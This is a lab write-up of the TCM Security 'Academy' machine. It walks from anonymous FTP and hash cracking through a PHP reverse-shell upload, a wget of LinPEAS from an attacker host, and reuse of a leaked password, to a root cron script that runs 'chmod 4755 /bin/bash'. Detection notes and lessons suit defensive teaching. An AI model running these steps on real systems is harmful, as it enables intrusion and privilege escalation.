# Academy — TCM Security PEH Course (Academy Machine)

**Target:** 192.168.1.11
**Date:** December 18–22, 2026
**Difficulty:** Beginner/Intermediate
**Final privilege:** root

---

## Attack Chain Summary

1. **Nmap** scan reveals FTP (21), SSH (22), and HTTP (80) open.
2. **Anonymous FTP** login is allowed → download `note.txt`, a developer note leaking a raw SQL `INSERT` statement containing a student registration number and a password **hash**.
3. **Gobuster** directory brute-force on port 80 uncovers `/academy` (a student portal) and `/phpmyadmin`.
4. **Hash identification + Hashcat** crack the MD5 hash from the note using `rockyou.txt` → plaintext password `student`.
5. Log into the `/academy` portal as the student (regno `10201321` / `student`).
6. The profile page's **photo upload** has no file-type filter → upload a PHP reverse shell disguised as a photo.
7. Catch the shell with **Netcat** → land as `www-data`.
8. Transfer and run **LinPEAS** → find a MySQL password hard-coded in the web app's PHP config, and notice `/home/grimmie/backup.sh` is owned by user `grimmie`.
9. The leaked password is **reused** for SSH → log in directly as `grimmie`.
10. `grep` the cron files → `/etc/crontab` runs `/home/grimmie/backup.sh` **every minute as root** (no user field = root in system crontab).
11. `grimmie` owns `backup.sh` and can edit it freely → append `chmod 4755 /bin/bash`.
12. Wait for the next cron tick, then run `/bin/bash -p` → **root**.

---

## 1. Reconnaissance

### Theory
Before touching anything, a pentester needs a map of what's exposed. **Nmap** (Network Mapper) is the standard tool for **port scanning**: it sends crafted packets to a range of ports and interprets the responses to determine which services are listening and, with `-A` (aggressive mode), attempts to fingerprint their versions and run basic enumeration scripts (`-sC`/NSE scripts) against them. `-p-` tells it to scan **all 65535 TCP ports**, not just the common 1000 — important, because a hidden service on a high port is a classic place to miss a foothold.

### Execution
```
nmap -A -p- 192.168.1.11 -oN result.txt
```

**Results:**
| Port | Service | Version |
|------|---------|---------|
| 21/tcp | FTP | vsftpd 3.0.3 |
| 22/tcp | SSH | OpenSSH 7.9p1 Debian |
| 80/tcp | HTTP | Apache 2.4.38 (Debian) |

The FTP script results immediately flagged something important: **`ftp-anon: Anonymous FTP login allowed`**, plus a world-readable `note.txt` sitting in the FTP root.

**Why this matters:** an open port is not a vulnerability by itself — it's an *attack surface*. The anon-login flag is what turns port 21 from "informational" into "actionable."

**Detection note:** full-range, aggressive Nmap scans are noisy and easy to catch with an IDS/IPS or even basic firewall logging (many connection attempts across many ports in a short window). A blue team watching `vsftpd` logs would also see the anonymous login event itself.

---

## 2. FTP — Anonymous Access

### Theory
**vsftpd** (Very Secure FTP Daemon) supports an **anonymous** account by design, intended for public file distribution (e.g., software mirrors). When misconfigured — left enabled on a server that was never meant to be public-facing — it becomes a free, authentication-free entry point into whatever files sit in the FTP root.

### Execution
```
ftp 192.168.1.11
Name: Anonymous
Password: (blank)
ftp> ls
-rw-r--r--   1 1000   1000   776 May 30 2021 note.txt
ftp> get note.txt
```

**Content of `note.txt`:**
```
Hello Heath !
Grimmie has setup the test website for the new academy.
I told him not to use the same password everywhere, he will change it ASAP.

I couldn't create a user via the admin panel, so instead I inserted directly into the database with the following command:

INSERT INTO `students` (`StudentRegno`, `studentPhoto`, `password`, `studentName`,
`pincode`, `session`, `department`, `semester`, `cgpa`, `creationdate`, `updationDate`) VALUES
('10201321', '', 'cd73502828457d15655bbd7a63fb0bc8', 'Rum Ham', '777777', '', '', '', '7.60', '2021-05-29 14:36:56', '');

The StudentRegno number is what you use for login.

Let me know what you think of this open-source project, it's from 2020 so it should be
secure... right?
We can always adapt it to our needs.

-jdelta
```

This single file hands us: a valid **login identifier** (`10201321`), a **password hash**, and two free pieces of social/OSINT-style intel — the password-reuse warning ("don't use the same password everywhere, **he will change it ASAP**" — foreshadowing, since he never does) and a sarcastic hint that the underlying CMS is an old, unmaintained open-source project (worth a version-specific vulnerability search in a real engagement).

**Why this works:** the developer treated FTP as a private scratch space for leaving notes to a colleague, not realizing it was reachable by anyone, unauthenticated.

**Detection note:** anonymous FTP sessions are trivially logged by vsftpd (`xferlog`/syslog) — a `get note.txt` by an unauthenticated anonymous user is a loud, unambiguous indicator of compromise that should never appear in a healthy log.

---

## 3. Web Enumeration

### Theory
**Gobuster** performs **directory/file brute-forcing**: it takes a wordlist of common directory and file names and requests each one against the target, flagging anything that doesn't return a generic 404. This surfaces content that isn't linked anywhere on the visible site — admin panels, backup directories, forgotten apps.

### Execution
```
gobuster dir -u http://192.168.1.11 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Key hits:**
```
academy      (Status: 301) → http://192.168.1.11/academy/
phpmyadmin   (Status: 301) → http://192.168.1.11/phpmyadmin/
server-status (Status: 403)
```

The Apache default page (port 80 root) only showed the generic "It works" placeholder and a plain 404 for guessed paths — nothing useful on its own. It was the brute-force, not the visible site, that revealed `/academy`, the actual application matching the note's database schema.

**Detection note:** directory brute-forcing generates a very distinctive log signature — hundreds/thousands of requests from one IP in seconds, mostly 404s. Rate-limiting or a WAF rule on request-frequency-per-source would catch this immediately.

---

## 4. Cracking the Hash

### Theory
The hash from `note.txt` needed two things: **identification** (what algorithm produced it?) and **cracking** (recovering the plaintext). `hash-identifier` matches a hash's length and character set against known formats to narrow the candidates. Once identified, **Hashcat** performs a **dictionary attack**: it hashes every word in a wordlist (here, the famous leaked-password list `rockyou.txt`) with the same algorithm and compares the output to the target hash. A match means the plaintext is recovered — this only works because `rockyou.txt` contains millions of real, previously-breached passwords, and humans tend to reuse the same weak ones.

### Execution
```
hash-identifier cd73502828457d15655bbd7a63fb0bc8
→ Possible Hashes: MD5

hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
→ cd73502828457d15655bbd7a63fb0bc8:student
```

Password recovered: **`student`**

**Why this works:** MD5 is a fast, unsalted hashing algorithm with no built-in slowdown — exactly the opposite of what you want for storing passwords (algorithms like bcrypt/argon2 are deliberately slow to resist this). Combined with a weak, dictionary-common password, cracking took under a second.

**Detection note:** this attack happens entirely offline against a hash the attacker already exfiltrated — there's nothing for the target server to log. The real control point was earlier: the hash should never have been exposed via the FTP note in the first place, and it should never have been MD5 to begin with.

---

## 5. Unrestricted File Upload → Reverse Shell

### Theory
Logging in as the student (`10201321` / `student`) reaches a profile page with a **photo upload** field. Many web apps validate uploads only by checking the file **extension** on the client side (JavaScript) or not at all server-side — trusting that a "photo" field will only ever receive images. If the server never verifies the actual file **content** (MIME type / magic bytes) or restricts the extension server-side, an attacker can upload a server-side script (here, PHP) instead of an image. If that script lands in a web-accessible directory, requesting it in a browser causes the **web server itself to execute the attacker's code**.

A **reverse shell** flips the normal connection direction: instead of the attacker connecting *to* the target (which firewalls often block inbound), the payload makes the **target connect out** to a listener the attacker controls — which outbound firewall rules are far less likely to block.

### Execution
1. Uploaded `php-reverse-shell.php` (a standard PHP reverse-shell payload, IP/port edited to point back to the attacker box) through the "Upload New Photo" field on `my-profile.php`.
2. Started a listener:
   ```
   nc -nvlp 4444
   ```
3. Browsed to the uploaded file's path to trigger execution.
4. Shell caught:
   ```
   whoami → www-data
   ```

**Why this works:** the application trusted the upload field's intended purpose (photos) without enforcing it. There was no extension whitelist, no content-type validation, and the uploads directory was both writable and directly reachable over HTTP — the three conditions that together turn a convenience feature into remote code execution.

**Detection note:** a web application firewall (WAF) or upload filter that inspects file *content* (not just extension) would block this outright. At the infrastructure level, serving the uploads directory with PHP execution **disabled** (e.g., via a `.htaccess`/Apache config stripping script execution in that path) would neutralize the payload even if the upload itself succeeded. An EDR or auditd rule flagging `www-data` spawning a shell (`sh`/`bash` as a child of `apache2`/`php-fpm`) is also a classic, high-fidelity detection.

---

## 6. Password Reuse → SSH as grimmie

### Theory
Landing as `www-data` is rarely the end goal — it's a low-privilege service account. **LinPEAS** is an enumeration script that automates the search for common Linux privilege-escalation vectors: SUID binaries, writable files owned by other users, cron jobs, credentials left in config files, kernel exploits, and more. Since the box has no internet access for the attacker to simply `wget` it onto the target, it has to be **transferred manually** (e.g., via a quick local HTTP server on the attacker box and `wget`/`curl` on the target).

### Execution
```
# attacker box
python3 -m http.server 8000

# target (www-data shell)
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

**Findings:**
- `/home/grimmie/backup.sh` — owned by `grimmie`, world-unwritable but **noted** as a backup script of interest.
- Hardcoded credentials in the web app's own config files:
  ```
  /var/www/html/academy/includes/config.php:
    $mysql_password = "My_V3ryS3cur3_P4ss";
  ```

Remembering the FTP note's warning about password reuse ("don't use the same password everywhere... he will change it ASAP"), the MySQL password was tried directly against SSH for the `grimmie` account:

```
ssh grimmie@192.168.1.11
Password: My_V3ryS3cur3_P4ss
→ whoami: grimmie
```

**Why this works:** the developer ignored their own warning. A credential meant for one service (the application's database connection) was reused verbatim as a human user's login password — a single leaked secret compromised two separate trust boundaries.

**Detection note:** SSH login logging (`/var/log/auth.log`) would show an interactive password login for `grimmie` immediately following unrelated web/FTP activity from the same source IP — a correlation rule across log sources would catch the pivot. More fundamentally, credentials should never be shared across a service account and a human account, and secrets shouldn't live in plaintext inside web-root config files at all (environment variables or a secrets manager are the fix).

---

## 7. Cron-Job Privilege Escalation → root

### Theory
Linux's **cron** daemon runs scheduled jobs. The **system-wide** crontab, `/etc/crontab`, has a special syntax: each line includes a **user-name field** specifying which account the job runs as — unlike a per-user crontab (`crontab -e`), which has no such field and always runs as whoever owns it. A line in `/etc/crontab` with **no user field at all** is a strong indicator the job is running as **root** by default/misconfiguration.

If a script executed by such a job is **writable by a lower-privileged user**, that user can inject arbitrary commands into it — and those commands will execute with whatever privilege the cron job runs under. This is a textbook **cron-job privilege escalation**.

The chosen payload abuses the **SUID (Set User ID)** bit: normally, a program runs with the privileges of the user who *launches* it. A file with the SUID bit set instead always runs with the privileges of the file's **owner**, regardless of who executes it. Setting SUID on `/bin/bash` (owned by root) means *any* user who runs that binary gets a root shell.

### Execution
```
grimmie@academy:~$ grep -r backup /etc/cron*
/etc/crontab:* * * * * /home/grimmie/backup.sh
```
No user field → runs as **root**, every minute.

```
grimmie@academy:~$ ls -la backup.sh
-rwxr-xr-- 1 grimmie administrator 112 ... backup.sh
```
Owned by `grimmie` — and we **are** `grimmie` — so it's freely editable.

Appended one line via `nano`:
```bash
#!/bin/bash
rm /tmp/backup.zip
zip -r /tmp/backup.zip /var/www/html/academy/includes
chmod 700 /tmp/backup.zip
chmod 4755 /bin/bash
```

After waiting for the next minute's cron tick:
```
grimmie@academy:~$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1168776 ... /bin/bash
grimmie@academy:~$ /bin/bash -p
bash-5.0# whoami
root
```

The `-rws` in the permissions string (an `s` where the execute bit would be) confirms SUID is active. `/bin/bash -p` was used instead of a plain `/bin/bash` because modern Bash **drops elevated privileges by default** for safety when it detects a mismatch between real and effective UID; `-p` ("privileged") tells it to preserve them instead.

**Why this works:** ownership, not execution context, is what mattered. `grimmie` never needed root access directly — they only needed to control a file that **root** would blindly execute a minute later. The root cron job was, in effect, a privileged process willing to run anything `grimmie` handed it.

**Detection note:** file-integrity monitoring (e.g., `auditd` watching `/home/*/backup.sh` and `/etc/crontab` for writes, or tools like Tripwire/AIDE) would flag the modification instantly. A SUID-bit audit (`find / -perm -4000` run periodically and diffed against a known-good baseline) would catch `/bin/bash` suddenly appearing in that list, which should never happen on a hardened system. Root-owned cron jobs pointing at files writable by non-root users are themselves a misconfiguration that any permissions audit should flag before exploitation is even possible.

---

## Lessons Learned

- **Anonymous FTP is rarely worth the convenience.** If it must stay enabled, the directory it serves needs to be audited like any other public web root — nothing sensitive, ever.
- **Never leave secrets or hints in files reachable without authentication** — not passwords, not hashes, not even a "friendly reminder" note. It handed over a username, a crackable hash, and a tech-stack hint in one shot.
- **Hash algorithm choice matters.** Fast, unsalted MD5 for password storage is effectively no protection against an offline dictionary attack.
- **Validate uploads by content, not by field intent or extension.** "It's a photo upload field" is not a security control.
- **Password reuse is still the single most common escalation path** in real environments — one leaked application secret compromised a human SSH account.
- **Audit `/etc/crontab` and any root-run scheduled job for writability by lower-privileged users.** A root cron job pointing at a non-root-owned, writable script is a guaranteed privilege-escalation vector — it's not a matter of *if* it gets abused, only *when* someone notices.
- **SUID on an interpreter/shell is instant full compromise.** Any write primitive into a root-run script is, functionally, a direct path to `chmod 4755 /bin/bash`.

---

*Write-up by XENOS*
[github.com/obadahamed](https://github.com/obadahamed) · [obadahamed.github.io](https://obadahamed.github.io)
